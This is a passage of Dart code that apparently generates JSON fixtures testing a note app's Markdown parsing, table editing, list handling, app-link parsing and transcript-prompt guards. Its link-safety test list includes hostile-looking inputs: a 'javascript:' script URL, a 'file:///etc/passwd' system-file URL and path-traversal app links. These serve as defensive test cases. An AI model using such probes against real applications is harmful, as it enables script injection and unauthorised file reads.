    ('one\ntwo', 0, 7),
    ('a **b c** d', 0, 5),
    ('`code` x', 2, 2),
    ('```\nx\n```', 4, 4),
    ('see https://x.org/a now', 6, 6),
    ('#garten', 2, 4),
    (r'\*y', 1, 3),
    ('12. x', 1, 1),
    ('| a | b |\n|---|---|', 2, 6),
    ('| a | b |\n|---|---|', 12, 12),
    ('![x](photo:$photoA)', 3, 3),
  ]) {
    ring(text, start, end);
  }
  for (final (text, fromStart, fromEnd, start, end) in [
    ('Mama calls Papa', 1, 1, 12, 12),
    ('Mama calls Papa', 12, 12, 1, 1),
    ('[a]{.from-1} [b]{.to-1} c d', 24, 24, 26, 26),
    ('[a]{.from-2} b c', 13, 13, 15, 15),
    ('[a]{.ring} b', 1, 1, 11, 11),
    ('ab', 0, 1, 1, 2),
    ('a\n| b |\n|---|', 0, 0, 4, 4),
    ('🧠 ü\nx', 2, 3, 4, 5),
    // Ends that overlap or hang on nothing.
    ('a b', 0, 0, 1, 1),
    ('a b', 0, 3, 2, 2),
    ('a `b`', 0, 0, 3, 3),
    ('a\nb', 0, 3, 2, 2),
    ('a  b', 2, 2, 3, 3),
  ]) {
    arrow(text, fromStart, fromEnd, start, end);
  }
  for (final (text, index) in [
    ('[a]{.ring .from-1} [b]{.to-1}', 0),
    ('[a]{.ring .from-1} [b]{.to-1}', 1),
    ('[a]{ .ring }', 0),
    ('[[c]{.ring}]{.from-1} [d]{.to-1}', 0),
    ('[[c]{.ring}]{.from-1} [d]{.to-1}', 1),
    ('🧠 [ü]{.from-1}\r\n[x]{.to-1 .ring}', 0),
    ('🧠 [ü]{.from-1}\r\n[x]{.to-1 .ring}', 1),
  ]) {
    removeDoodle(text, index);
  }
  // The format bar's edits keep the doodles of the words they format.
  const doodled = '[Mama]{.ring} calls [Papa]{.to-1} [x]{.from-1}';
  toggle(doodled, 2, 2, MarkdownSpanKind.bold);
  toggle(doodled, 0, 13, MarkdownSpanKind.bold);
  toggle(doodled, 2, 2, MarkdownSpanKind.code);
  toggle(doodled, 2, 2, MarkdownSpanKind.underline);
  colour(doodled, 2, 2, MarkdownColour.red);
  size(doodled, 21, 25, MarkdownSize.large);
  highlight(doodled, 23, 23, MarkdownHighlight.green);
  link(doodled, 23, 23, 'https://x.org');
  link('see docs here', 6, 6, ' https://x.org/a b(c)\\ ');
  link('see [docs](https://x.org) here', 6, 6, 'https://y.org');
  link('see [docs](https://x.org) here', 4, 25, '');
  link('see ', 4, 4, 'https://x.org/*x*');
  link('', 0, 0, r'https://x.org/[a]\]');
  // "Link to…" puts an app link with its target's name (#261).
  link('go ', 3, 3, 'oldbrainfix://unsorted', 'Unsorted [all] *');
  link('see Frogs', 6, 6, 'oldbrainfix://frogs', 'Frogs');
  link('see', 1, 1, '  ');
  link('one two\nthree', 4, 13, 'u');
  link('🧠 x', 2, 3, 'https://x.org/ ü');
  for (final (text, start, end) in [
    ('a\nb c\nd', 3, 4),
    ('a\nb\nc', 0, 3),
    ('a\n\nb', 2, 2),
    ('', 0, 0),
    ('x ```` y\r\nz', 0, 0),
    ('a\n```\nb\n```', 0, 3),
    ('x | y\n-|-\nz', 0, 0),
    ('a\n```sh\nb\nc\n```\nd', 9, 9),
    ('```\nb', 5, 5),
    ('```\n```', 0, 0),
    ('x\n```', 3, 3),
    ('```\na\n```\nb', 4, 11),
    ('🧠\n~~~\nü\n~~~', 4, 4),
    ('🧠 ü', 3, 1),
  ]) {
    codeBlock(text, start, end);
  }
  toggle('a\n```\nb c\n```', 7, 7, MarkdownSpanKind.bold);
  toggle('a\n```\nb c\n```', 0, 13, MarkdownSpanKind.italic);
  link('a\n```\nb c\n```', 6, 9, 'https://x.org');
  line('a\n```\nb c\n```', 0, 13, MarkdownBlockKind.quote);
  for (final kind in MarkdownBlockKind.values) {
    line('one\ntwo', 0, 7, kind);
    line('# a\n- b\n  1. c\n> d', 0, 17, kind);
    line('', 0, 0, kind);
    line('  plain', 2, 2, kind);
  }
  line('1. one\n2. two', 0, 13, MarkdownBlockKind.numbered);
  line('1. a\nb', 5, 5, MarkdownBlockKind.numbered);
  line('1. a\n  1. b\nc', 12, 12, MarkdownBlockKind.numbered);
  line('a\nb', 0, 2, MarkdownBlockKind.quote);
  line('  - one', 7, 7, MarkdownBlockKind.numbered);
  line('x\r\ny', 0, 4, MarkdownBlockKind.bullet);
  indent('- a\n- b\nc', 0, 9, false);
  indent(' - a\n  - b', 0, 10, false);
  indent('  - a\n\t- b\nc', 0, 12, true);
  indent('- a', 0, 0, true);
  indent('1. a', 4, 4, false);
  // Three levels (obf-1187): under the words of the item above, the items
  // further in going along, numbered from 1 when first of their level.
  indent('- a\n  - b\n  - c', 15, 15, false);
  indent('- a\n  - b\n    - c', 17, 17, false);
  indent('- a\n- b\n  - c\n- d', 4, 13, false);
  indent('1. a\n2. b\n3. c', 9, 9, false);
  indent('10. a\n11. b', 11, 11, false);
  indent('\t- a\n\t- b', 9, 9, false);
  indent('-\tx\n- b', 7, 7, false);
  indent('- 🧠\n- ü', 6, 6, false);
  indent('- a\n  - b\n    - c', 17, 17, true);
  indent('- a\n  - b\n    - c', 9, 9, true);
  indent('- a\n  1. x\n  2. b', 17, 17, true);
  indent('1. a\n   1. b\n   2. c', 19, 19, true);
  indent('\t- a\n\t\t- b\r\n\t\t\t- c', 18, 18, true);
  // The table editor's edits, `start` and `end` a code point within the
  // table.
  void tableEdit(
    String op,
    String text,
    int at,
    Map<String, Object?> args,
    MarkdownChange Function(int at) edit,
  ) => edits.add({
    ...args,
    'op': op,
    'start': at,
    'end': at,
    'text': text,
    'result': change(text, edit(u16(text, at))),
  });
  const grid = 'x\r\n| a | b |\r\n|:-|-:|\r\n| c | d | e |\r\n| f |\r\n\r\ny';
  const flagged =
      '<!-- first column headings -->\n| 🧠 | ü |\n|---|---|\n\n# next';
  for (final (cell, row, column) in [
    ('# x', 1, 1),
    ('- x', 0, 0),
    ('a|b', 2, 1),
    ('`a|b` \\| c', 1, 0),
    ('a\r\nb\nc\rd', 2, 0),
    ('  **ü**\t', 1, 1),
    (r'x\', 0, 1),
    ('x', 3, 0),
    ('x', 0, 2),
  ]) {
    tableEdit('setCell', grid, 5, {
      'cell': cell,
      'column': column,
      'row': row,
    }, (at) => MarkdownTables.setCell(grid, at, row, column, cell));
  }
  tableEdit('setCell', flagged, 40, {
    'cell': '日記',
    'column': 0,
    'row': 0,
  }, (at) => MarkdownTables.setCell(flagged, at, 0, 0, '日記'));
  for (final index in [0, 1, 3, 4]) {
    tableEdit('insertRow', grid, 5, {
      'index': index,
    }, (at) => MarkdownTables.insertRow(grid, at, index));
    tableEdit('insertColumn', grid, 5, {
      'index': index,
    }, (at) => MarkdownTables.insertColumn(grid, at, index));
    tableEdit('deleteRow', grid, 5, {
      'index': index,
    }, (at) => MarkdownTables.deleteRow(grid, at, index));
    tableEdit('deleteColumn', grid, 5, {
      'index': index,
    }, (at) => MarkdownTables.deleteColumn(grid, at, index));
  }
  for (final (column, align) in [
    (0, MarkdownAlign.center),
    (1, MarkdownAlign.none),
    (0, MarkdownAlign.left),
    (1, MarkdownAlign.right),
    (2, MarkdownAlign.left),
  ]) {
    tableEdit('setAlign', grid, 5, {
      'align': align.name,
      'column': column,
    }, (at) => MarkdownTables.setAlign(grid, at, column, align));
  }
  tableEdit('setAlign', flagged, 40, {
    'align': MarkdownAlign.right.name,
    'column': 1,
  }, (at) => MarkdownTables.setAlign(flagged, at, 1, MarkdownAlign.right));
  for (final (from, to) in [(0, 2), (2, 0), (1, 1), (0, 3)]) {
    tableEdit('moveRow', grid, 5, {
      'from': from,
      'to': to,
    }, (at) => MarkdownTables.moveRow(grid, at, from, to));
    tableEdit('moveColumn', grid, 5, {
      'from': from,
      'to': to,
    }, (at) => MarkdownTables.moveColumn(grid, at, from, to));
  }
  for (final (text, at) in [
    (grid, 5),
    (flagged, 0),
    (flagged, 34),
    ('x\n| a |\n|---|', 3),
    ('a\n| b |\n|-|', 0),
  ]) {
    tableEdit(
      'headingColumn',
      text,
      at,
      {},
      (at) => MarkdownTables.toggleHeadingColumn(text, at),
    );
    tableEdit('deleteRow', text, at, {
      'index': 0,
    }, (at) => MarkdownTables.deleteRow(text, at, 0));
    tableEdit('deleteColumn', text, at, {
      'index': 0,
    }, (at) => MarkdownTables.deleteColumn(text, at, 0));
  }
  // Sorting a table's rows by a column (obf-1052).
  String sortColumn(List<String> cells) =>
      ['| h |', '|---|', for (final c in cells) '| $c |'].join('\n');
  final sortIds = [for (var i = 9; i > 0; i--) 'box$i'].iterator;
  final sortTexts = [
    '| Item | Price | Weight | Date | Note |\n|---|--:|---|---|---|\n'
        '| Milk | 1,29 € | 1 kg | 24.11.2026 | |\n'
        '| Äpfel | 12,50 € | 500 g | 2026-01-05 | b |\n'
        '| eggs | € 3 | 3,5 kg | 3/1/2026 | A |\n'
        '| Bread |  | 0,75 kg | | ☐ x |\n'
        '| zebra | 0,99 € | 2 | 29.2.2024 | 🧠 |\n'
        '| milk | 1,29 € | 1 kg | 24.11.2026 |',
    for (final cells in [
      ['1.234', '12,5', '999'],
      ['1,234', '1.5', '999'],
      ['1.234.567', '2,345', '3'],
      ['1,234', '567', '2,000'],
      ['0.500', '2', '0,5'],
      ['0.500', '2'],
      ["1'234.5", '1\u00a0234.25 €', '999', '1\u202f000'],
      ['1’000,5', '2'],
      ["1'234.5", '1’000,5'],
      ['1,5', '2.5'],
      ['1.2,3', '4'],
      ['1,23,456', '4'],
      ['1.234 567', '4'],
      ['3 x 4', '5'],
      ['ca. 5', '6'],
      ['10:30', '9:15'],
      ['٣', '4'],
      ['12.', '3,-', '7kg', '1st', '5'],
      ['€', '5'],
      ['−7 %', '-€5', '€-6', '+4', '€ +2', r'\$1'],
      ['- 3', '4'],
      ['12345678901234567890123', '12345678901234567890122.9', '-0', '0.0'],
      ['-0.000001', '007', '7.000', '-7', '-7.5'],
      ['24.11.2026', '2026-01-05', '3/1/2026', '29.2.2024', '01.01.2000'],
      ['31.02.2026', '1.1.2026'],
      ['29.2.2026', '1.1.2026'],
      ['29.2.1900', '1.1.2026'],
      ['29.2.2000', '31.12.1999', '30.4.2026'],
      ['31.4.2026', '1.1.2026'],
      ['24.11.26', '1.1.2026'],
      ['24/11/2026', '1/1/2026'],
      ['2026.11.24', '1.1.2026'],
      ['2026-11-24.', '1.1.2026'],
      ['2026', '2025'],
      ['Zebra', 'äpfel', 'Müller', 'muller', 'Apfel', 'eclair', 'Straße'],
      ['strasse', 'Œuvre', 'oeuvre', 'ǅ', 'İ', 'i'],
      ['🧠', 'ａ', 'Ａ', '\ue000'],
      ['**b**', '*a*', '`c`', '[d](u)', '~~e~~'],
      ['', ''],
      ['', 'x', '', '1'],
      [for (var i = 0; i < 40; i++) '${i % 3} kg'],
      [for (var i = 0; i < 40; i++) i.isEven ? 'Ä' : 'a'],
    ])
      sortColumn(cells),
    TextBoxes.convert(
      sortColumn(['☐ b', '☐\ufe0f a', '✅ c', '☐ c']),
      format: TextFormats.markdown,
      newId: () => (sortIds..moveNext()).current,
    ),
    '${MarkdownTables.headingColumnLine}\r\nItem|  Price\r\n:--- | ---:\r\n'
        '  bread | 2,50 € | beyond\r\n| milk |1 €|\r\neggs | 12 €\r\n\r\nafter',
    '| a | b |\n|---|---|\n| x | 2 |\n| y |\n|  | 1 |\n| z | 3 |',
    '| only |\n|---|',
  ];
  final sorts = [
    for (final text in sortTexts)
      if (MarkdownTables.all(text) case [final table, ...])
        {
          'columns': [
            for (var c = 0; c <= table.columns; c++)
              {
                'ascending': MarkdownTables.sortedRows(table, c),
                'column': c,
                'descending': MarkdownTables.sortedRows(
                  table,
                  c,
                  descending: true,
                ),
                'kind': MarkdownTables.sortKind(table, c).name,
              },
          ],
          'text': text,
        },
  ];
  for (final text in [sortTexts.first, ...sortTexts.reversed.take(4)]) {
    final table = MarkdownTables.all(text).first;
    final at = cp(text, table.rows.first.start) + 1;
    for (var c = 0; c <= table.columns; c++) {
      for (final descending in [false, true]) {
        tableEdit(
          'sortRows',
          text,
          at,
          {'column': c, 'descending': descending},
          (at) => MarkdownTables.sortRows(text, at, c, descending: descending),
        );
      }
    }
  }
  tableEdit('sortRows', 'plain', 3, {
    'column': 0,
    'descending': false,
  }, (at) => MarkdownTables.sortRows('plain', at, 0));
  for (final (text, at) in [
    ('', 0),
    ('abc def', 5),
    ('abc\ndef', 1),
    ('abc\ndef', 4),
    ('abc\n\ndef', 4),
    ('abc\n  \n\ndef', 5),
    ('abc\n', 4),
    ('a\r\nb', 0),
    ('  a\rb', 1),
    ('a | b\n-|-\nc | d\n# next', 2),
    ('🧠\n', 1),
  ]) {
    tableEdit(
      'insertTable',
      text,
      at,
      {},
      (at) => MarkdownTables.insert(text, at),
    );
  }
  return {
    'cases': [
      for (final text in texts)
        {
          'blocks': [
            for (final b in Markdown.parse(text))
              {
                'contentStart': cp(text, b.contentStart),
                'end': cp(text, b.end),
                'kind': b.kind.name,
                'level': b.level,
                'line': b.line,
                'number': b.number,
                if (b.table != null) 'row': b.row,
                'spans': [for (final s in b.spans) span(text, s)],
                'start': cp(text, b.start),
              },
          ],
          // The tables and images, the blocks that stand in place of
          // their lines (ADR 0060).
          'embeds': [
            for (final e in Markdown.embeds(text))
              {
                'end': cp(text, e.end),
                'firstLine': e.firstLine,
                'kind': switch (e) {
                  MarkdownTable() => 'table',
                  MarkdownImage() => 'image',
                },
                'lastLine': e.lastLine,
                'start': cp(text, e.start),
              },
          ],
          'images': [
            for (final i in MarkdownImages.all(text))
              {
                'alt': i.alt,
                'altEnd': cp(text, i.altEnd),
                'altStart': cp(text, i.altStart),
                'end': cp(text, i.end),
                'line': i.line,
                'photo': i.photo,
                'start': cp(text, i.start),
              },
          ],
          'photos': MarkdownImages.photos(text),
          'codeBlocks': [
            for (final b in Markdown.parse(text))
              if (b.code case final c? when b.line == c.firstLine)
                {
                  'closed': c.closed,
                  'end': cp(text, c.end),
                  'fence': c.fence,
                  'firstLine': c.firstLine,
                  'info': c.info,
                  'language': c.language,
                  'lastLine': c.lastLine,
                  'start': cp(text, c.start),
                },
          ],
          // Doodles (obf-1184, ADR 0061).
          'doodles': [
            for (final d in MarkdownDoodles.all(text)) doodle(text, d),
          ],
          'escaped': Markdown.escape(text),
          'html': Markdown.html(text),
          'lines': [
            for (var p = 0; p <= text.runes.length; p++)
              Markdown.lineAt(text, u16(text, p)),
          ],
          'plain': Markdown.plain(text),
          // As it shows where no tap uncovers it (obf-1190).
          'screen': Markdown.screenText(text),
          'shortcuts': [
            for (var p = 0; p <= text.runes.length; p++)
              if (Markdown.shortcutAt(text, u16(text, p))) p,
          ],
          'tags': [
            for (final t in Markdown.tags(text))
              {
                'end': cp(text, t.end),
                'start': cp(text, t.start),
                'tag': t.tag,
              },
          ],
          'tables': [for (final t in MarkdownTables.all(text)) table(text, t)],
          // Task list items as boxes and boxes as task list items (#263).
          'taskBoxes': Markdown.taskBoxes(text, 0, text.length).text,
          'taskLists': Markdown.taskLists(text),
          // Web addresses (#222), in it formatted and as a plain text, and
          // its tags as a plain text.
          'autolinks': [
            for (final (s, e) in Markdown.autolinks(text))
              [cp(text, s), cp(text, e)],
          ],
          'plainAutolinks': [
            for (final (s, e) in Markdown.plainAutolinks(text))
              [cp(text, s), cp(text, e)],
          ],
          'plainTags': [
            for (final t in Markdown.plainTags(text))
              {
                'end': cp(text, t.end),
                'start': cp(text, t.start),
                'tag': t.tag,
              },
          ],
          'text': text,
          'uses': Markdown.uses(text),
          'words': [
            for (var p = 0; p <= text.runes.length; p++)
              switch (Markdown.wordAt(text, u16(text, p))) {
                (final s, final e) => [cp(text, s), cp(text, e)],
              },
          ],
        },
    ],
    'edits': edits,
    // The colours and sizes (obf-1181, ADR 0059), and those a selection
    // shows.
    'colours': [
      for (final c in MarkdownColour.values)
        {'css': c.css, 'dark': c.dark, 'light': c.light, 'name': c.name},
    ],
    'sizes': [
      for (final s in MarkdownSize.values)
        {'css': s.css, 'mark': s.mark, 'name': s.name, 'scale': s.scale},
    ],
    // The highlights' colours (obf-1182), and the one a selection shows.
    'highlights': [
      for (final h in MarkdownHighlight.values)
        {'css': h.css, 'dark': h.dark, 'light': h.light, 'name': h.name},
    ],
    'highlightAt': [
      for (final (text, start, end) in [
        ('==a ==b=={.green} c==', 6, 6),
        ('==a ==b=={.green} c==', 2, 2),
        ('==a ==b=={.green} c==', 2, 7),
        ('x', 0, 0),
        ('[a]{.red}', 1, 1),
        ('==a==\n==b=={.pink}', 2, 9),
        ('**==x=={.blue}**', 4, 5),
        ('==🧠=={.orange} ==ü==', 17, 17),
        ('==🧠=={.orange} ==ü==', 2, 3),
      ])
        {
          'end': end,
          'highlight': ?Markdown.highlightAt(
            text,
            u16(text, start),
            u16(text, end),
          )?.name,
          'start': start,
          'text': text,
        },
    ],
    'styleAt': [
      for (final (text, start, end) in [
        ('[a [b]{.large}]{.red}', 4, 4),
        ('[a [b]{.large}]{.red}', 1, 1),
        ('[a [b]{.large}]{.red}', 1, 5),
        ('x', 0, 0),
        ('[a]{.red}\n[b]{.blue}', 1, 11),
        ('**[x]{.grey}**', 3, 4),
        ('[🧠]{.small} [ü]{.orange .x-large}', 14, 14),
      ])
        switch (Markdown.styleAt(text, u16(text, start), u16(text, end))) {
          final style => {
            'colour': ?style.colour?.name,
            'end': end,
            'size': ?style.size?.name,
            'start': start,
            'text': text,
          },
        },
    ],
    'sorts': sorts,
    // The photos shown beside a text: those it does not place (obf-1183).
    'imagesBeside': [
      for (final (format, text, photos) in [
        (
          TextFormats.markdown,
          '![](photo:$photoB)\nx\n![y](photo:$photoB)\n![](photo:$upper)',
          [photoA, photoB, photoC],
        ),
        (TextFormats.plain, '![](photo:$photoB)', [photoA, photoB]),
        (TextFormats.markdown, '', [photoA]),
        (TextFormats.markdown, '```\n![](photo:$photoA)\n```', [photoA]),
      ])
        {
          'beside': MarkdownImages.beside(format, text, photos),
          'format': format,
          'photos': photos,
          'text': text,
        },
    ],
    // Enter in a list item (obf-1186): the next item, or the list ended
    // on an empty one; no result where Enter puts in a line break alone.
    // `start` and `end` in code points.
    'enters': [
      for (final (text, start, end) in [
        ('- milk', 6, 6),
        ('* milk', 6, 6),
        ('  + milk', 8, 8),
        ('\t- milk', 7, 7),
        ('-\tmilk', 6, 6),
        ('- a\n- b', 3, 3),
        ('1. milk', 7, 7),
        ('1. a\n1. b', 9, 9),
        ('  1. a\n  1. b', 13, 13),
        ('007. x', 6, 6),
        ('999999999. x', 12, 12),
        ('1) a', 4, 4),
        ('- milk and eggs', 10, 10),
        ('- milk', 2, 2),
        ('- milk', 1, 1),
        ('- milk old', 6, 10),
        ('- milk old', 10, 6),
        ('- a\n- b', 2, 6),
        ('- ', 2, 2),
        ('-', 1, 1),
        ('a\n  1. ', 7, 7),
        ('- ☐ milk', 8, 8),
        ('- ☐${TextBoxes.encodeId('a7k2')} milk', 13, 13),
        ('1. ✅ milk', 9, 9),
        ('- ☐ milk', 3, 3),
        ('- ☐️ milk', 3, 3),
        ('- ☐${TextBoxes.encodeId('a7k2')} ', 9, 9),
        ('> - milk', 8, 8),
        ('> 1. milk', 9, 9),
        ('> - ', 4, 4),
        ('> milk', 6, 6),
        ('```\n- milk\n```', 10, 10),
        ('| a |\n|---|\n- x', 15, 15),
        ('🧠 x\n- ü', 7, 7),
        ('- a\r\n- b', 8, 8),
        ('# a', 3, 3),
        ('', 0, 0),
        // Further in (obf-1187): the next item keeps its level, an empty
        // one goes one level out.
        ('- a\n  - b', 9, 9),
        ('1. a\n   1. b', 12, 12),
        ('- a\n  - ', 8, 8),
        ('- a\n  - b\n    - ', 16, 16),
        ('1. a\n   1. b\n   2. ', 19, 19),
        ('- a\n  - ☐ ', 10, 10),
        ('> - a\n>   - ', 12, 12),
      ])
        {
          'end': end,
          'result': ?switch (Markdown.enter(
            text,
            u16(text, start),
            u16(text, end),
          )) {
            final c? => change(text, c),
            null => null,
          },
          'start': start,
          'text': text,
        },
    ],
    // Backspace where an item's words start (obf-1187): its mark taken
    // off; no result where Backspace deletes as it does. `at` in code
    // points.
    'unlists': [
      for (final (text, at) in [
        ('- milk', 2),
        ('* milk', 2),
        ('1. milk', 3),
        ('  - milk', 4),
        ('- a\n  - b', 8),
        ('\t-\ta', 3),
        ('- ', 2),
        ('- ☐ milk', 2),
        ('- ☐ milk', 4),
        ('> - a', 4),
        ('- a\r\n- b', 7),
        ('🧠\n- ü', 4),
        ('- milk', 3),
        ('- milk', 1),
        ('- milk', 0),
        ('1) a', 3),
        ('```\n- a\n```', 6),
        ('a b', 2),
        ('> a', 2),
        ('', 0),
      ])
        {
          'at': at,
          'result': ?switch (Markdown.unlist(text, u16(text, at))) {
            final c? => change(text, c),
            null => null,
          },
          'text': text,
        },
    ],
    'mayOpen': {
      for (final url in [
        'https://x.org',
        'HTTP://x.org',
        'mailto:a@x.org',
        'javascript:alert(1)',
        'file:///etc/passwd',
        'intent://x',
        'x.org',
        ' https://x.org',
        'ʜttps://x.org',
        '',
        'oldbrainfix://note/note:a',
        'OldBrainFix://settings/backups',
        'oldbrainfix://file/a/b.pdf',
        'oldbrainfix://file/../b.pdf',
        'oldbrainfix://capture/voice',
        'oldbrainfix://x',
      ])
        url: Markdown.mayOpen(url),
    },
    // App links (#261, ADR 0046): what each reads as, null for none,
    // and the link it writes back.
    'appLinks': {
      for (final url in [
        'oldbrainfix://note/note:3f2a',
        'oldbrainfix://area/topic:x%20y%2F%C3%BC',
        'oldbrainfix://area/topic:x y',
        'oldbrainfix://agenda',
        'OLDBRAINFIX://unsorted',
        'oldbrainfix://settings',
        'oldbrainfix://settings/alarms',
        'oldbrainfix://settings/backups',
        'oldbrainfix://settings/sync',
        'oldbrainfix://settings/nothing',
        'oldbrainfix://routines',
        'oldbrainfix://profile',
        'oldbrainfix://frogs',
        'oldbrainfix://session/new',
        'oldbrainfix://guide',
        'oldbrainfix://guide/getting-started',
        'oldbrainfix://guide/getting-started#set-up',
        'oldbrainfix://guide/Getting',
        'oldbrainfix://file/Scans/Tax%202026.pdf',
        'oldbrainfix://file/a%3Ab',
        'oldbrainfix://file/a/%2E%2E/b',
        'oldbrainfix://note/%C3',
        'oldbrainfix://agenda#x',
        'oldbrainfix://agenda?x',
        'oldbrainfix://capture/voice',
      ])
        url: switch (AppLink.parse(url)) {
          null => null,
          final link => {
            'anchor': link.anchor,
            'guide': link.kind == AppLinkKind.guide
                ? link.guideAddress('de')
                : null,
            'kind': link.kind.name,
            'target': link.target,
            'url': link.url,
          },
        },
    },
    // Whether a pasted text looks like code (#213).
    'looksLikeCode': {
      for (final text in [
        '',
        '#!/bin/bash\necho hi',
        '#!',
        ' #!/bin/bash',
        'int main() {\n  return 0;\n}',
        'def f(x):\n    y = x\n    return y',
        '{\n  "a": 1,\n  "b": [1, 2]\n}\n',
        'for f in *; do\n\techo "\$f"\n\tls "\$f"\ndone',
        '.card {\r\n  color: red;\r\n}',
        'x;\r    y\rz',
        'a;\nb;',
        'one;\ntwo\nthree\nfour',
        'Milk\nEggs\nBread',
        '- milk\n- eggs\n    - free range\n    - brown',
        '* a;\n+ b;\n\t- c',
        'Recipe:\n    1 cup flour\n    2 eggs\nMix well.\nBake.',
        '# Shopping\n- **milk**\n- eggs',
        'x\n\u00a0\u00a0\u00a0\u00a0y\nz;',
        'ä;\nö {\n} ü',
        '\n\n   \n\t\n',
      ])
        text: TextFormats.looksLikeCode(text),
    },
  };
}

/// The lead-ins Whisper gets: name lists as given, and three stores,
/// each seen in English and German: one with the Starter Set, one with
/// names too long to all fit, one with more names than are listed. Then
/// Transcripts guarded against the prompts Whisper got.
Map<String, Object?> _transcriptPrompts() {
  final lists = [
    (names: ['Work', 'Garten', 'Fahrradladen'], terms: ['Unsortiert']),
    (names: <String>[], terms: <String>[]),
    (names: <String>[], terms: [' Unsorted ', '', 'Agenda']),
    (
      names: [' Work ', '', 'work', 'WORK', '  ', '﻿Home ', 'home'],
      terms: <String>[],
    ),
    (
      names: [
        'ΟΔΟΣ',
        'οδοσ',
        'Straße',
        'STRASSE',
        'İstanbul',
        'istanbul',
        '𐐀',
        '𐐨',
      ],
      terms: <String>[],
    ),
    (names: ['x' * 500, 'Work', '🚲 Fahrrad', 'Café'], terms: ['Unsortiert']),
    (names: [for (var i = 0; i < 100; i++) 'N$i'], terms: <String>[]),
    (
      names: [
        for (var i = 0; i < 200; i++) 'Grundstücksverwaltungsangelegenheit $i',
      ],
      terms: ['Unsortiert', 'Routine', 'Agenda'],
    ),
    (names: ['Work'], terms: ['y' * 500]),
  ];
  final stores = <String, void Function(Places)>{
    'starters': (places) {
      places.plantStarterSet({
        for (final area in starterSet) ...{
          area.slug,
          for (final topic in area.topics) topic.slug,
        },
      });
      final car = places.areas().firstWhere((a) => a.starter == 'car');
      places.rename(car.id, 'Bike');
      final kids = places.addArea('Kids');
      places.addTopic(kids.id, 'School');
    },
    'many': (places) {
      places.plantStarterSet({'household', 'kitchen', 'garden', 'work'});
      places.addArea('garten');
      places.addArea('🚲 Fahrrad');
      places.addArea(
        'Grundstücksverwaltungsangelegenheiten der Familie '
        'Müller-Lüdenscheidt',
      );
      final short = places.addArea('Kurz');
      for (var i = 1; i <= 45; i++) {
        places.addTopic(short.id, 'K$i');
      }
      // "k1" beside "K1", as it may arrive from elsewhere (obf-1220).
      _arrivedTopic(places.store, short.id, 'k1');
    },
    'numbers': (places) {
      final numbers = places.addArea('Nummern');
      for (var i = 1; i <= 50; i++) {
        places.addTopic(numbers.id, '$i');
      }
    },
  };
  final texts = {
    for (final locale in ['en', 'de']) locale: _uiTexts(locale),
  };
  final storeJson = <String, Object?>{};
  final views = <Map<String, Object?>>[];
  for (final MapEntry(key: name, value: build) in stores.entries) {
    final store = _store();
    try {
      final places = Places(store);
      build(places);
      storeJson[name] = [for (final e in store.allEntries()) e.toJson()];
      for (final MapEntry(key: locale, value: ui) in texts.entries) {
        final prompts = TranscriptPrompts.forPlaces(
          places,
          terms: ui.terms,
          areaName: (area) => _shownName(ui.starters, area.starter, area.name),
          topicName: (topic) =>
              _shownName(ui.starters, topic.starter, topic.name),
        );
        views.add({
          'store': name,
          'locale': locale,
          'english': prompts.english,
          'german': prompts.german,
        });
      }
    } finally {
      store.close();
    }
  }
  const words = ['Unsortiert', 'Routine', 'Agenda'];
  const places = ['Arzt', 'Work', 'Meetings'];
  final german = TranscriptPrompts.of(names: places, terms: words).german;
  const leadIn = TranscriptPrompts.germanLeadIn;
  final guards = [
    (names: places, terms: words, transcript: leadIn),
    (names: places, terms: words, transcript: ' $leadIn'),
    (
      names: places,
      terms: words,
      transcript: '$leadIn Morgen um zehn den Zahnarzt anrufen.',
    ),
    (names: places, terms: words, transcript: 'Arzt, Work, Meetings.'),
    (
      names: places,
      terms: words,
      transcript: 'Morgen um zehn zum Arzt, Rezept nicht vergessen.',
    ),
    (names: places, terms: words, transcript: german),
    (names: places, terms: words, transcript: 'Unsortiert, Routine, Agenda.'),
    (
      names: places,
      terms: words,
      transcript:
          'notiz auf deutsch mit englischen wörtern. nach dem meeting das '
          'update ans team. feedback vor der deadline!',
    ),
    (names: places, terms: words, transcript: '$leadIn $leadIn'),
    (
      names: places,
      terms: words,
      transcript: 'Notiz auf Deutsch mit englischen Wörtern:',
    ),
    (
      names: places,
      terms: words,
      transcript: 'Notiz auf Deutsch mit englischen Sätzen.',
    ),
    (
      names: places,
      terms: words,
      transcript: 'Nach dem Meeting das Update ans Team.',
    ),
    (names: places, terms: words, transcript: 'Brot holen. $leadIn'),
    (
      names: places,
      terms: words,
      transcript: 'Erst Arzt, Work, Meetings – dann Pause.',
    ),
    (names: places, terms: words, transcript: 'Arzt – Work – Meetings'),
    (names: places, terms: words, transcript: 'Arzt und Work.'),
    (names: places, terms: words, transcript: 'Work, Arzt.'),
    (names: ['Garten'], terms: words, transcript: 'Garten.'),
    (names: ['Arzt', 'Work'], terms: words, transcript: 'Arzt, Work.'),
    (names: ['Arzt', 'Work'], terms: words, transcript: 'Work, Arzt.'),
    (
      names: ['Haushalt', 'Küche'],
      terms: words,
      transcript: 'Haushalt, Küche, Milch kaufen.',
    ),
    (
      names: ['Dr. Müller', 'Müller-Lüdenscheidt', 'Garten'],
      terms: <String>[],
      transcript: '„Dr. Müller, Müller-Lüdenscheidt, Garten“',
    ),
    (
      names: ['İstanbul', 'Straße', 'Café', '🚲 Fahrrad'],
      terms: <String>[],
      transcript: 'İSTANBUL, Straße, CAFÉ, 🚲 Fahrrad. Bis bald',
    ),
    (names: places, terms: words, transcript: ''),
    (names: places, terms: words, transcript: ' ... '),
    (names: <String>[], terms: <String>[], transcript: '$leadIn Hallo.'),
  ];
  return {
    'germanLeadIn': TranscriptPrompts.germanLeadIn,
    'maxLength': TranscriptPrompts.maxLength,
    'maxNames': TranscriptPrompts.maxNames,
    'lists': [
      for (final (:names, :terms) in lists)
        if (TranscriptPrompts.of(names: names, terms: terms) case final p)
          {
            'names': names,
            'terms': terms,
            'english': p.english,
            'german': p.german,
          },
    ],
    'ui': {
      for (final MapEntry(key: locale, value: ui) in texts.entries)
        locale: {'terms': ui.terms, 'starters': ui.starters},
    },
    'stores': storeJson,
    'views': views,
    'guards': [
      for (final (:names, :terms, :transcript) in guards)
        {
          'names': names,
          'terms': terms,
          'transcript': transcript,
          'guarded': TranscriptPrompts.of(
            names: names,
            terms: terms,
          ).guard(transcript),
        },
    ],
  };
}

const _json = JsonEncoder.withIndent('  ');

void _write(File file, String text) {
  file.parent.createSync(recursive: true);
  file.writeAsStringSync(text);
}

/// The store's schema, as SQLite keeps it, in a stable order, and the
/// version it records (ADR 0034).
String _schema(Directory work) {
  final path = '${work.path}/schema.db';
